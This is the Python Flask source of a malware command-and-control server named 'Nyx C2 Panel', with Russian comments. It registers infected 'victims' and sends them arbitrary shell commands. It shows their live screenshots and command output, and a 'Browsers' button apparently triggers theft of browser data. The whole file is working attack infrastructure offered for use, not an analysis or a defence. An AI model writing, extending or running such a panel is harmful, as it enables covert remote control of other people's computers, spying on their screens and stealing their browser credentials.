from flask import Flask, request, jsonify, render_template_string, Response
import base64, time

app = Flask(__name__)
victims = {}
commands = {}

HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>Nyx C2 Panel</title>
    <meta charset="utf-8">
    <style>
        body { background: #111; color: #0f0; font-family: monospace; padding: 20px; }
        .victim { border: 1px solid #0f0; margin: 10px 0; padding: 10px; }
        .cmd-input { background: #000; color: #0f0; border: 1px solid #0f0; width: 70%; padding: 5px; }
        .btn { background: #0f0; color: #000; border: none; padding: 5px 10px; cursor: pointer; margin-left: 5px; }
        .output { background: #000; padding: 10px; white-space: pre-wrap; max-height: 200px; overflow-y: auto; margin-top: 5px; border: 1px dashed #0f0; }
        .screen { max-width: 100%; border: 1px solid #f00; margin-top: 10px; min-height: 100px; }
    </style>
</head>
<body>
    <h1>[N]yx C2 Panel</h1>
    <div id="victims"></div>
    <script>
        let activeVictims = {};

        function fetchVictims() {
            fetch('/api/victims').then(r => r.json()).then(data => {
                for (let id in data) {
                    let v = data[id];
                    // Если жертвы еще нет на странице, создаем для нее блок
                    if (!activeVictims[id]) {
                        activeVictims[id] = true;
                        let div = document.createElement('div');
                        div.className = 'victim';
                        div.id = 'victim-' + id;
                        div.innerHTML = `
                            <b>ID: ${id}</b> | Host: ${v.info.host} | User: ${v.info.user} | Last Seen: <span id="seen-${id}">0</span>s ago
                            <br><img class="screen" id="img-${id}" src="/screen/${id}?t=${Date.now()}">
                            <br><input type="text" class="cmd-input" id="cmd-${id}" placeholder="enter cmd..." onkeypress="if(event.key==='Enter') sendCmd('${id}')">
                            <button class="btn" onclick="sendCmd('${id}')">Run</button>
                            <button class="btn" onclick="getBrowsers('${id}')">Browsers</button>
                            <div class="output" id="out-${id}">${v.last_output || ''}</div>
                        `;
                        document.getElementById('victims').appendChild(div);
                    } else {
                        // Если блок уже есть, просто обновляем данные
                        document.getElementById('seen-' + id).innerText = v.last_seen;
                        // Обновляем скриншот (добавляем метку времени, чтобы браузер не кэшировал)
                        let img = document.getElementById('img-' + id);
                        if (img) img.src = '/screen/' + id + '?t=' + Date.now();
                        // Обновляем вывод только если он изменился
                        let outDiv = document.getElementById('out-' + id);
                        if (outDiv && outDiv.getAttribute('data-last') !== v.last_output) {
                            outDiv.innerText = v.last_output;
                            outDiv.setAttribute('data-last', v.last_output);
                        }
                    }
                }
                
                // Удаляем блоки тех, кто отключился
                for (let id in activeVictims) {
                    if (!data[id]) {
                        let el = document.getElementById('victim-' + id);
                        if (el) el.remove();
                        delete activeVictims[id];
                    }
                }
            });
        }

        function sendCmd(id) {
            let cmd = document.getElementById('cmd-' + id).value;
            if (!cmd) return;
            fetch('/api/cmd', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({id: id, cmd: cmd})});
            document.getElementById('cmd-' + id).value = '';
            // Очищаем старый вывод, чтобы было видно, что команда выполняется
            document.getElementById('out-' + id).innerText = 'Executing...';
        }

        function getBrowsers(id) {
            fetch('/api/cmd', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({id: id, cmd: '__browsers__'})});
            document.getElementById('out-' + id).innerText = 'Collecting browsers...';
        }

        setInterval(fetchVictims, 3000);
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(HTML)

@app.route('/api/checkin', methods=['POST'])
def checkin():
    data = request.json
    vid = data['id']
    if vid not in victims:
        victims[vid] = {'last_seen': time.time(), 'info': data['info'], 'last_output': ''}
        commands[vid] = []
    victims[vid]['last_seen'] = time.time()
    victims[vid]['info'] = data['info']
    
    # Если есть команда, отдаем её
    if commands.get(vid):
        return jsonify({'cmd': commands[vid].pop(0)})
    return jsonify({'cmd': None})

@app.route('/api/upload_screen', methods=['POST'])
def upload_screen():
    data = request.json
    vid = data['id']
    if vid in victims:
        victims[vid]['screenshot'] = data['image']
        victims[vid]['last_seen'] = time.time()
    return jsonify({'ok': True})

@app.route('/api/upload_log', methods=['POST'])
def upload_log():
    data = request.json
    vid = data['id']
    if vid in victims:
        # Заменяем \n на реальные переносы строк для красивого вывода
        text = data['text'].replace('\\n', '\n')
        victims[vid]['last_output'] = text
        victims[vid]['last_seen'] = time.time()
    return jsonify({'ok': True})

@app.route('/api/victims')
def get_victims():
    now = time.time()
    res = {}
    for k, v in victims.items():
        if now - v['last_seen'] < 15: # Показываем тех, кто онлайн (был активен последние 15 сек)
            res[k] = {
                'info': v['info'],
                'last_seen': int(now - v['last_seen']),
                'last_output': v.get('last_output', '')
            }
    return jsonify(res)

@app.route('/screen/<vid>')
def get_screen(vid):
    if vid in victims and 'screenshot' in victims[vid]:
        return Response(base64.b64decode(victims[vid]['screenshot']), mimetype='image/jpeg')
    return '', 404

@app.route('/api/cmd', methods=['POST'])
def queue_cmd():
    data = request.json
    vid = data['id']
    cmd = data['cmd']
    if vid in commands:
        commands[vid].append(cmd)
    return jsonify({'ok': True})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, threaded=True)
